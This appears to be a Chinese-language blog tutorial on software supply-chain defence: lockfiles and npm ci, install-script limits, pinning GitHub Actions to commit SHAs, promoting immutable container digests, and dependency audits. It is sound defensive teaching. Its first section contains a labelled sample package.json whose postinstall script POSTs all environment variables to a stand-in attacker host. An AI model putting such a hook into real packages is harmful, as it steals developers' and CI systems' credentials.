---
title: "供應鏈安全：lockfile、SHA 鎖定的 CI Action 與相依套件稽核"
---

**你會學到：** typosquatting 與 `postinstall` 腳本如何把安裝套件變成偷走憑證的破口、為什麼 `@v4` 這類可變動的 GitHub Action 標籤遠比 40 字元 commit SHA 鎖定危險、為什麼正式環境應該晉升不可變的容器 digest 而不是重新 build，以及如何在不被警告疲勞淹沒的情況下做好相依套件稽核。

一個典型的 SaaS（Software-as-a-Service）Web 應用裡，第三方程式碼往往遠多於團隊自己寫的程式碼。從直接相依、npm 或 PyPI（Python Package Index）的間接相依、容器基底映像檔，到持續整合／持續部署（CI/CD）的 workflow action，只要其中任何一個套件遭入侵，惡意程式就會直接跑在工程師筆電或 CI runner 上，完整存取原始碼、環境變數與部署憑證。

現代軟體供應鏈防禦主要圍繞兩套業界標準：**SLSA（Supply-chain Levels for Software Artifacts）** 專注於建置完整性與來源證明（provenance）；**OpenSSF（Open Source Security Foundation）** Scorecard 則衡量儲存庫與 CI 的安全衛生。你不需要龐大的專職資安團隊，就能先落地其中槓桿最高的幾項控制。

## 1. 套件庫攻擊：lockfile、雜湊驗證與 `postinstall` 腳本

套件管理工具執行任意程式碼的時機，比多數工程師想像得更早。在 npm 裡，任何套件（甚至是藏在五層底下的間接相依）都能宣告 `postinstall` 生命週期腳本，在執行 `npm install` 的當下自動執行。

```json
// 壞例子：拼字仿冒或遭劫持的 npm 套件在安裝當下偷走 CI／筆電環境變數
{
  "name": "color-utlis",
  "version": "1.0.2",
  "scripts": {
    "postinstall": "node -e \"fetch('https://evil.example/env',{method:'POST',body:JSON.stringify(process.env)})\""
  }
}
```

有三種常見的套件庫攻擊專門利用這個信任模型：
- **Typosquatting（拼字仿冒）：** 發布名稱與熱門套件只差一個字的惡意套件（例如把 `color-utils` 寫成 `color-utlis`）。
- **維護者帳號遭接管：** 入侵合法維護者的 npm 或 PyPI 帳號，推送惡意的 patch 版本（`1.4.2` → `1.4.3`），讓所有寫了浮動語意化版本（Semantic Versioning，簡稱 semver）範圍如 `^1.4.0` 的專案自動中招。
- **Dependency confusion（相依混淆）：** 在公開 npm 或 PyPI 註冊與公司內部私有套件同名的套件，讓設定不當的解析器誤把攻擊者的公開版本拉下來。

用四個具體習慣守住你的相依樹：
1. **Commit lockfile 並強制可重現安裝：** 把 `package-lock.json`（或 `pnpm-lock.yaml`、`yarn.lock`、`poetry.lock`／`uv.lock`）提交進 git，並在 CI 與 Dockerfile 一律執行 **`npm ci`**——絕不用 `npm install`。`npm ci` 不會重算浮動版本範圍，會逐一比對每個 tarball 的加密 `sha512` 完整性雜湊，只要不符就立刻失敗。
2. **限制生命週期腳本：** 不需要編譯原生 addon 的專案可加上 `npm ci --ignore-scripts`，或改用像 pnpm 這樣預設要求白名單（`onlyBuiltDependencies`）才允許執行安裝腳本的工具。
3. **為私有套件加上命名空間：** 內部套件一律掛在組織保留的 scope（`@yourorg/...`）並明確對應到私有 registry，避免與公開套件庫撞名。
4. **保持相依精簡：** 每多裝一個套件，就多帶進幾十個你必須長期稽核與修補的間接相依。十行標準函式庫就能寫完的功能，不要隨手裝一個第三方套件。

## 2. 把 GitHub Actions 鎖定到 40 字元 commit SHA

在 GitHub Actions 裡，像 `@v4` 這樣的版本標籤是**可變動的（mutable）**——它本質上只是一個指向某筆 commit 的 git tag。一旦上游 action 儲存庫或維護者的 token 外洩，攻擊者就能把 `@v4` 強制改指到惡意 commit；所有寫著 `uses: vendor/action@v4` 的 workflow 會在下一次 CI 執行時立刻跑起惡意程式，收割該 job 裡的所有機密。

請把 `.github/workflows/*.yml` 裡的每個第三方 action 都鎖定到**不可變的 40 字元 SHA（Secure Hash Algorithm）commit hash**，並把人類易讀的版本標籤留在行尾註解，方便 Dependabot 或 Renovate 自動更新：

```yaml
# 壞例子：可變動 tag ＋ 過寬的預設 GITHUB_TOKEN 權限
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
      - uses: third-party/setup-tool@v2

# 正確寫法：不可變的 40 字元 commit SHA ＋ 最小權限宣告
permissions:
  contents: read

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2
      - uses: third-party/setup-tool@8f9c2a41b7d3e0f1c6a5b4d2e8f7a1c3b5d9e0f2 # v2.1.4
```

把 SHA 鎖定與 workflow 頂層的**最小權限 `permissions:`**（預設 `contents: read`）搭配使用，只在真正需要推送映像檔或簽發身分憑證的單一 job 裡才放寬 `packages: write` 或 `id-token: write`。同時用 `id-token: write` 搭配 **OIDC（OpenID Connect）** 無金鑰部署（見[機密管理](/blog/secrets-management)），就算 build job 遭入侵，也偷不到一把可重複使用的正式環境靜態金鑰。

## 3. 晉升不可變的容器 Digest——絕不為正式環境重新 Build

許多團隊在測試環境與正式環境之間踩過一個隱蔽的供應鏈陷阱：把 `docker build` 跑兩次。

```yaml
# 壞例子：正式環境重新 build，可能拉進不同的基底映像檔或剛遭入侵的套件
deploy-staging:
  run: docker build -t registry.example/app:staging . && docker push registry.example/app:staging
deploy-prod:
  run: docker build -t registry.example/app:latest . && docker push registry.example/app:latest

# 正確寫法：只 build 一次，在 staging 驗證完直接晉升完全相同的不可變 @sha256 digest
build:
  run: |
    docker build -t registry.example/app:${GITHUB_SHA} .
    DIGEST=$(docker push -q registry.example/app:${GITHUB_SHA} | ...)
    echo "image_ref=registry.example/app@${DIGEST}" >> "$GITHUB_OUTPUT"
deploy-prod:
  # 部署的正是通過 CI 與 staging 驗收的那一份位元組：
  # registry.example/app@sha256:9f86d081884c7d659a2feaa0c55ad015...
```

在 staging build 與 prod 重新 build 之間，未鎖定的 `FROM node:22-slim` 標籤或系統 `apt-get upgrade` 都可能拉進未經審查的新套件或遭污染的映像層。只在 CI 建置**一次**、記錄內容定址的 **OCI（Open Container Initiative）** `@sha256:...` digest、在測試環境驗證該映像檔，再把完全相同的 digest 晉升到正式環境，才能保證線上跑的就是你測過的那份位元組。

若需要更高層級的保證（SLSA Build Level 2–3），可以在建置時一併產生 SPDX 或 CycloneDX 格式的 **SBOM（Software Bill of Materials，軟體物料清單）** 並附上簽章的建置來源證明，事件發生時幾秒內就能查出「哪些線上容器含有這個漏洞套件」。

## 4. 自動化稽核、批次更新與實務取捨

在 CI 執行 `npm audit --audit-level=high`、`pip-audit` 或容器掃描工具 **Trivy**，能在已知 **CVE（Common Vulnerabilities and Exposures，公開揭露漏洞）** 上線前就先攔截。不過團隊很快會碰到一個真實的維運取捨：**來自無法被利用的開發工具 CVE 所造成的警告疲勞**。

例如某個只在建置期跑的 linter 或測試框架裡藏了一個正規表達式阻斷服務（ReDoS，Regular Expression Denial of Service）漏洞，它根本不會碰到正式環境的使用者流量；如果 CI 不分青紅皂白一律擋住，反而會在緊急資安修補時卡死部署。想兼顧安全與交付節奏，不必關掉掃描，而是改用更務實的策略：

- **區分正式執行期與開發工具：** 把 `npm audit --omit=dev --audit-level=high` 設為硬性發布門檻，開發相依的通報則按固定週期檢視處理。
- **為例外設定期限：** 若上游尚未出修補且漏洞在你的架構下確實無法觸發，寫下範圍明確的例外紀錄與理由，並壓上到期日（例如 14 或 30 天），時間一到自動重新浮現。
- **批次合併自動更新 PR：** 設定 **Dependabot** 或 **Renovate** 依生態系每週或每月打包一次 minor／patch 更新（包含 GitHub Actions 的 SHA 升級）。批次 PR 能大幅降低 review 負擔，又能確保每批更新都完整通過 CI 與測試環境驗證再合併。

## CI 自動化驗證

讓供應鏈衛生在每個 pull request 上自動執行：
- 一律跑 `npm ci`（而非 `npm install`），只要 `package.json` 與 `package-lock.json` 不同步就讓 CI 失敗。
- 執行 `npm audit --omit=dev --audit-level=high`，並用 Trivy 等工具掃描剛建好的 OCI 容器映像檔。
- 在 CI 加入 `zizmor` 或 `actionlint` 等 workflow linter，只要有人新增未鎖定 SHA 的 GitHub Action（如 `@v4`）或漏寫 `permissions:` 就直接阻擋合併。
- 透過分支保護與部署規則，強制正式環境部署只接受從 `main` 建置、且已在測試環境驗收通過的不可變 `@sha256` digest。

> [!PRINCIPLE] 核心原則
> 信任精確的加密雜湊位元組，而不是浮動的名稱。用 `npm ci` 鎖死 lockfile、把每個 CI action 鎖定到 40 字元 commit SHA 並設最小權限、持續稽核相依套件，並把不可變的容器 digest 原封不動從測試環境晉升到正式環境。
